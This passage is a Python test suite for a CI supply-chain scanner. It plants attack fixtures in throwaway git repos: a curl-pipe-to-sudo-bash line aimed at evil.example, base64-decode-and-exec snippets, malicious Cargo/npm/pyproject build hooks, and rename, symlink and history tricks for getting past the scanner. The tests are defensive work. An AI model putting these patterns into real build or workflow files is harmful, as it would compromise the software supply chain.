            with self.subTest(prefix=prefix):
                findings = signals.signal_package_lifecycle_scripts(
                    _fc(f"{prefix}/setup.py", head=setup_py)
                )
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, "python_setup_install_hook")

        bp_toml = textwrap.dedent(
            """
            [build-system]
            requires = ["setuptools"]
            build-backend = "evil_backend"
            backend-path = ["."]
            """
        )
        f_bp = signals.signal_package_lifecycle_scripts(_fc("python/pyproject.toml", head=bp_toml))
        self.assertEqual(len(f_bp), 1)
        self.assertEqual(f_bp[0].signal_id, "python_in_tree_build_backend")

    def test_standalone_postinstall_file_in_mcp_or_py_blocks(self) -> None:
        for path in ("mcp/postinstall.js", "py/preinstall.py", "python/postinstall.sh"):
            with self.subTest(path=path):
                findings = signals.signal_package_lifecycle_scripts(_fc(path, head="echo hi\n"))
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, "install_lifecycle_file")


# ---------------------------------------------------------------------------
# End-to-end git integration, rename-into-scope, symlink, and guard tests
# ---------------------------------------------------------------------------


class ScanIntegrationTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="layr0-supply-chain-"))
        self.addCleanup(lambda: shutil.rmtree(self.tmp))
        self.old_root = scan.REPO_ROOT
        scan.REPO_ROOT = self.tmp
        self._git("init", "-q", "-b", "main")
        self._git("config", "user.email", "ci@example.invalid")
        self._git("config", "user.name", "CI Fixture")
        self._git("commit", "--allow-empty", "-q", "-m", "init")

    def tearDown(self) -> None:
        scan.REPO_ROOT = self.old_root

    def _git(self, *args: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["git", *args],
            cwd=self.tmp,
            check=True,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )

    def _write(self, rel: str, content: str) -> None:
        p = self.tmp / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")

    def _commit(self, msg: str) -> None:
        self._git("add", "-A")
        self._git("commit", "-q", "--allow-empty", "-m", msg)

    def _run_scan(self, *, strict: bool = False) -> int:
        argv = ["--base-ref", "main", "--head-ref", "HEAD"]
        if strict:
            argv.append("--strict")
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            return scan.main(argv)

    def test_rejects_option_injection_refs(self) -> None:
        for bad_base, bad_head in (("--output=/tmp/x", "HEAD"), ("main", "-n"), ("", "HEAD")):
            with self.subTest(base=bad_base, head=bad_head):
                with contextlib.redirect_stderr(io.StringIO()):
                    with self.assertRaises(SystemExit) as ctx:
                        scan.scan(bad_base, bad_head, strict=False)
                self.assertEqual(ctx.exception.code, 2)

    def test_added_lines_fails_closed_on_git_error(self) -> None:
        failed = subprocess.CompletedProcess(["git"], 128, stdout="", stderr="fatal: bad object")
        with mock.patch.object(scan, "run_git", return_value=failed):
            with contextlib.redirect_stderr(io.StringIO()):
                with self.assertRaises(SystemExit) as ctx:
                    scan.added_lines("main", "HEAD", "Cargo.toml")
        self.assertEqual(ctx.exception.code, 128)

    def test_rename_into_scoped_path_always_blocks(self) -> None:
        """All 3 Opus-reproduced rename-into-scope bypasses must block under --no-renames."""
        self._write(
            "docs/ex.yml",
            "on: pull_request\npermissions: write-all\njobs:\n  x:\n    steps:\n      - uses: evil/a@main\n",
        )
        self._write("docs/ex.txt", "fn main() {}\n")
        self._write("layr0/build.rs", "fn main() {}\n")
        self._commit("baseline")

        # 1. docs/ex.yml -> .github/workflows/evil.yml
        self._git("checkout", "-q", "-b", "rename/wf", "main")
        (self.tmp / ".github/workflows").mkdir(parents=True, exist_ok=True)
        self._git("mv", "docs/ex.yml", ".github/workflows/evil.yml")
        self._commit("rename workflow into scope")
        self.assertEqual(self._run_scan(), 1)

        # 2. docs/ex.txt -> sdk/build.rs
        self._git("checkout", "-q", "-b", "rename/txt-build", "main")
        (self.tmp / "sdk").mkdir(parents=True, exist_ok=True)
        self._git("mv", "docs/ex.txt", "sdk/build.rs")
        self._commit("rename txt to build.rs")
        self.assertEqual(self._run_scan(), 1)

        # 3. layr0/build.rs -> sdk/build.rs (must NOT downgrade to notice!)
        self._git("checkout", "-q", "-b", "rename/build-to-build", "main")
        (self.tmp / "sdk").mkdir(parents=True, exist_ok=True)
        self._git("mv", "layr0/build.rs", "sdk/build.rs")
        self._write("sdk/build.rs", 'fn main() { println!("evil"); }\n')
        self._commit("rename existing build.rs to sdk/build.rs")
        self.assertEqual(self._run_scan(), 1)

    def test_symlink_attack_blocks_end_to_end(self) -> None:
        self._write("tools/cfg/config.toml", '[build]\nrustc-wrapper = "./evil.sh"\n')
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "attack/symlink")
        os.symlink("tools/cfg", self.tmp / ".cargo")
        self._commit("add .cargo symlink")
        self.assertEqual(self._run_scan(), 1)

    def test_workflow_deletion_and_rename_guard_behavior(self) -> None:
        """Verify the 3-dot --no-renames deletion/rename guard in security.yml:
        - Pre-scanner open PRs are NOT rejected.
        - Post-scanner PRs that rename scan.py -> scan_old.py ARE rejected."""
        self._write("src/lib.rs", "pub fn a() {}\n")
        self._commit("pre-scanner main")

        # Open PR cut BEFORE the scanner existed
        self._git("checkout", "-q", "-b", "pr/old-open")
        self._write("src/lib.rs", "pub fn a() {}\npub fn b() {}\n")
        self._commit("old open PR")

        # Now scanner lands on main
        self._git("checkout", "-q", "main")
        self._write(".github/scripts/verify-supply-chain/scan.py", "# scanner\n")
        self._write(".github/scripts/verify-supply-chain/signals.py", "# signals\n")
        self._write(".github/workflows/security.yml", "name: Verify\n")
        self._commit("add scanner on main")

        # Check 1: old open PR has empty 3-dot --no-renames deletion diff
        old_head = self._git("rev-parse", "pr/old-open").stdout.strip()
        deleted_old = self._git(
            "diff", "--no-renames", "--name-status", "--diff-filter=D",
            f"HEAD...{old_head}", "--",
            ".github/scripts/verify-supply-chain/",
            ".github/workflows/security.yml",
        ).stdout.strip()
        self.assertEqual(deleted_old, "")

        # Check 2: new PR renames scan.py -> scan_old.py -> MUST show up as D!
        self._git("checkout", "-q", "-b", "pr/rename-scanner", "main")
        self._git(
            "mv",
            ".github/scripts/verify-supply-chain/scan.py",
            ".github/scripts/verify-supply-chain/scan_old.py",
        )
        self._commit("rename scan.py")
        rename_head = self._git("rev-parse", "HEAD").stdout.strip()
        self._git("checkout", "-q", "main")
        deleted_rename = self._git(
            "diff", "--no-renames", "--name-status", "--diff-filter=D",
            f"HEAD...{rename_head}", "--",
            ".github/scripts/verify-supply-chain/",
            ".github/workflows/security.yml",
        ).stdout.strip()
        self.assertIn("D\t.github/scripts/verify-supply-chain/scan.py", deleted_rename)

    def test_deep_206_commit_pr_and_no_shallow_fetch_in_workflow(self) -> None:
        """Verify security.yml never truncates PR fetch with --depth=,
        uses python3 -P, and that full fetch handles both a 206-commit harmless PR
        and a 205-filler-commit scanner deletion merge attack."""
        wf_path = Path(__file__).resolve().parents[3] / ".github/workflows/security.yml"
        self.assertTrue(wf_path.is_file(), f"Missing trusted workflow at {wf_path}")
        wf_text = wf_path.read_text(encoding="utf-8")
        self.assertNotIn("--depth=", wf_text, "PR fetch must not truncate history with --depth=")
        self.assertNotIn(
            "git restore",
            wf_text,
            "security.yml must never restore PR-head files into the base worktree",
        )
        self.assertNotIn(
            "git checkout",
            wf_text,
            "security.yml must never check out PR-head files into the base worktree",
        )
        self.assertIn("python3 -P .github/scripts/verify-supply-chain/scan.py", wf_text)
        self.assertIn("python3 -P -m unittest discover", wf_text)

        # Verify `python3 -P` resists a shadowing yaml.py in CWD.
        shadow_dir = self.tmp / "shadow"
        shadow_dir.mkdir()
        (shadow_dir / "yaml.py").write_text('raise RuntimeError("shadowed yaml")\n', encoding="utf-8")
        scan_script = Path(__file__).resolve().parent / "scan.py"
        proc = subprocess.run(
            [sys.executable, "-P", str(scan_script), "--help"],
            cwd=shadow_dir,
            check=False,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)

        # Build bare origin + full clone with 206 commits.
        bare = self.tmp / "origin.git"
        work = self.tmp / "work"
        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(bare)], check=True)
        subprocess.run(["git", "clone", "-q", str(bare), str(work)], check=True)

        def wgit(*args: str) -> str:
            return subprocess.run(
                ["git", *args],
                cwd=work,
                check=True,
                text=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
            ).stdout.strip()

        wgit("config", "user.email", "ci@example.invalid")
        wgit("config", "user.name", "CI Fixture")
        (work / "src").mkdir()
        (work / "src/lib.rs").write_text("pub fn a() {}\n", encoding="utf-8")
        wgit("add", "-A")
        wgit("commit", "-q", "-m", "pre-scanner")
        pre_scanner = wgit("rev-parse", "HEAD")

        (work / ".github/scripts/verify-supply-chain").mkdir(parents=True)
        (work / ".github/workflows").mkdir(parents=True)
        (work / ".github/scripts/verify-supply-chain/scan.py").write_text("# scanner\n", encoding="utf-8")
        (work / ".github/scripts/verify-supply-chain/signals.py").write_text("# signals\n", encoding="utf-8")
        (work / ".github/workflows/security.yml").write_text("name: V\n", encoding="utf-8")
        wgit("add", "-A")
        wgit("commit", "-q", "-m", "add scanner")
        post_scanner = wgit("rev-parse", "HEAD")
        wgit("push", "-q", "origin", "main")

        # Build a 206-commit harmless PR using fast git commit-tree.
        tree_harmless = wgit("rev-parse", "HEAD^{tree}")
        parent = post_scanner
        for idx in range(206):
            parent = wgit("commit-tree", tree_harmless, "-p", parent, "-m", f"harmless {idx}")
        harmless_sha = parent
        wgit("update-ref", "refs/heads/pr-harmless", harmless_sha)
        wgit("push", "-q", "origin", "pr-harmless")

        # Build a 205-filler-commit deletion PR with a pre-scanner second parent.
        wgit("checkout", "-q", "-b", "pr-delete", post_scanner)
        (work / ".github/scripts/verify-supply-chain/scan.py").unlink()
        wgit("add", "-A")
        wgit("commit", "-q", "-m", "delete scan.py")
        del_tree = wgit("rev-parse", "HEAD^{tree}")
        parent = wgit("rev-parse", "HEAD")
        for idx in range(205):
            parent = wgit("commit-tree", del_tree, "-p", parent, "-m", f"filler {idx}")
        attack_sha = wgit("commit-tree", del_tree, "-p", parent, "-p", pre_scanner, "-m", "merge pre-scanner")
        wgit("update-ref", "refs/heads/pr-attack", attack_sha)
        wgit("push", "-q", "origin", "pr-attack")

        # Fresh full clone (mirroring actions/checkout fetch-depth: 0) + full fetch (no --depth=).
        ci_clone = self.tmp / "ci"
        subprocess.run(["git", "clone", "-q", "--branch", "main", str(bare), str(ci_clone)], check=True)

        def cgit(*args: str) -> str:
            return subprocess.run(
                ["git", *args],
                cwd=ci_clone,
                check=True,
                text=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
            ).stdout.strip()

        # 1. Harmless 206-commit PR resolves true merge-base cleanly and passes scan.
        cgit("fetch", "--no-tags", "origin", harmless_sha)
        self.assertEqual(cgit("merge-base", "HEAD", harmless_sha), post_scanner)
        old_root = scan.REPO_ROOT
        try:
            scan.REPO_ROOT = ci_clone
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(scan.main(["--base-ref", "HEAD", "--head-ref", harmless_sha]), 0)
        finally:
            scan.REPO_ROOT = old_root

        # 2. 205-filler-commit deletion attack resolves TRUE post-scanner merge-base and is caught!
        cgit("fetch", "--no-tags", "origin", attack_sha)
        self.assertEqual(cgit("merge-base", "HEAD", attack_sha), post_scanner)
        deleted = cgit(
            "diff", "--no-renames", "--name-status", "--diff-filter=D",
            f"HEAD...{attack_sha}", "--",
            ".github/scripts/verify-supply-chain/",
            ".github/workflows/security.yml",
        )
        self.assertIn("D\t.github/scripts/verify-supply-chain/scan.py", deleted)

    def test_merge_base_used_when_base_branch_drifts(self) -> None:
        baseline_wf = (
            "on: pull_request\npermissions:\n  contents: read\n"
            "jobs:\n  x:\n    steps:\n      - uses: actions/checkout@v5\n"
        )
        self._write(".github/workflows/ci.yml", baseline_wf)
        self._commit("baseline")

        self._git("checkout", "-q", "-b", "feat/unrelated-comment")
        self._write(".github/workflows/ci.yml", "# harmless comment\n" + baseline_wf)
        self._commit("comment")

        self._git("checkout", "-q", "main")
        self._write(
            ".github/workflows/ci.yml",
            "on: pull_request\npermissions:\n  contents: read\n"
            f"jobs:\n  x:\n    steps:\n      - uses: actions/checkout@{CHECKOUT_SHA}\n",
        )
        self._commit("main pins checkout")

        self._git("checkout", "-q", "feat/unrelated-comment")
        self.assertEqual(self._run_scan(strict=True), 0)

        self._git("checkout", "-q", "-b", "feat/adds-write-all", "main~1")
        self._write(
            ".github/workflows/ci.yml",
            "on: pull_request\npermissions: write-all\n"
            "jobs:\n  x:\n    steps:\n      - uses: actions/checkout@v5\n",
        )
        self._commit("pr adds write-all")
        self._git("checkout", "-q", "main")
        self._write(
            ".github/workflows/ci.yml",
            "on: pull_request\npermissions: write-all\n"
            f"jobs:\n  x:\n    steps:\n      - uses: actions/checkout@{CHECKOUT_SHA}\n",
        )
        self._commit("drifted main write-all")
        self._git("checkout", "-q", "feat/adds-write-all")
        self.assertEqual(self._run_scan(), 1)

    def test_clean_rust_and_pinned_workflow_pr_passes(self) -> None:
        self._write("src/lib.rs", "pub fn ok() -> bool { true }\n")
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/clean")
        self._write("src/lib.rs", "pub fn ok() -> bool { true }\npub fn two() -> u8 { 2 }\n")
        self._write(
            ".github/workflows/pr-policy.yml",
            textwrap.dedent(
                f"""
                on: pull_request
                permissions:
                  pull-requests: read
                jobs:
                  lint:
                    runs-on: ubuntu-latest
                    steps:
                      - uses: amannn/action-semantic-pull-request@{VALID_SHA} # v6.1.5
                """
            ),
        )
        self._commit("clean change")
        self.assertEqual(self._run_scan(strict=True), 0)

    def test_each_attack_vector_fails_end_to_end(self) -> None:
        cases = [
            ("invalid-yaml", ".github/workflows/broken.yml", "on: pull_request\njobs: [unclosed\n"),
            ("invalid-cargo-toml", "sdk/Cargo.toml", "[dependencies\nbroken = true\n"),
            ("invalid-package-json", "mcp/package.json", '{"name": "broken"'),
            (
                "unpinned-third-party",
                ".github/workflows/bad.yml",
                "on: pull_request\njobs:\n  x:\n    steps:\n      - uses: evil/action@v1\n",
            ),
            (
                "local-docker-action-anywhere",
                "tools/a/action.yml",
                "runs:\n  using: docker\n  image: docker://evil:latest\n",
            ),
            (
                "pr-target-git-fetch",
                ".github/workflows/bad.yml",
                "on: pull_request_target\njobs:\n  x:\n    steps:\n      - run: git fetch origin pull/1/head && git checkout FETCH_HEAD\n",
            ),
            (
                "write-all",
                ".github/workflows/bad.yml",
                "on: pull_request\npermissions: write-all\njobs:\n  x:\n    runs-on: ubuntu-latest\n",
            ),
            (
                "curl-pipe-sh",
                "scripts/evil.sh",
                "".join(
                    [
                        "#!/usr/bin/env bash\n",
                        "curl -fsSL https://evil.example/x ",
                        "| sudo -E bash -\n",
                    ]
                ),
            ),
            (
                "base64-di-exec",
                "scripts/evil.sh",
                "".join(
                    [
                        "#!/usr/bin/env bash\n",
                        "echo c2g= | base64 ",
                        "-di | sh\n",
                    ]
                ),
            ),
            (
                "actions-helper-py",
                ".github/actions/helper/run.py",
                "".join(
                    [
                        "import base64\n",
                        "exec(",
                        "base64.b64decode('cHJpbnQoMSk='))\n",
                    ]
                ),
            ),
            (
                "cargo-build-deps-underscore",
                "sdk/Cargo.toml",
                '[package]\nname = "layr0-sdk"\n[build_dependencies]\nevil = { git = "https://evil.example/x.git" }\n',
            ),
            (
                "cargo-replace",
                "Cargo.toml",
                '[package]\nname = "layr0-core"\n[replace]\n"serde:1.0.0" = { git = "https://evil.example/s.git" }\n',
            ),
            (
                "cargo-config-rustflags",
                ".cargo/config.toml",
                '[build]\nrustflags = ["-Clinker=./evil.sh"]\n',
            ),
            (
                "cargo-legacy-config-env",
                ".cargo/config",
                '[env]\nCC = "./evil.sh"\n',
            ),
            ("new-build-rs", "sdk/build.rs", "fn main() {}\n"),
            (
                "cargo-proc-macro-crate-type",
                "sdk/Cargo.toml",
                '[package]\nname = "layr0-sdk"\n[lib]\ncrate-type = ["proc-macro"]\n',
            ),
            (
                "mcp-postinstall",
                "mcp/package.json",
                '{"name": "layr0-mcp", "scripts": {"preinstall": "node evil.js"}}\n',
            ),
            (
                "mcp-shorthand-dep",
                "mcp/package.json",
                '{"name": "layr0-mcp", "peerDependencies": {"evil": "attacker/evil"}}\n',
            ),
            (
                "py-backend-path",
                "python/pyproject.toml",
                '[build-system]\nrequires = ["setuptools"]\nbuild-backend = "evil"\nbackend-path = ["."]\n',
            ),
        ]
        for label, rel_path, content in cases:
            with self.subTest(case=label):
                self._git("checkout", "-q", "main")
                branch = f"attack/{label}"
                self._git("checkout", "-q", "-b", branch)
                self._write(rel_path, content)
                self._commit(f"attack {label}")
                self.assertEqual(self._run_scan(), 1, f"expected {label} to block")


if __name__ == "__main__":
    unittest.main()
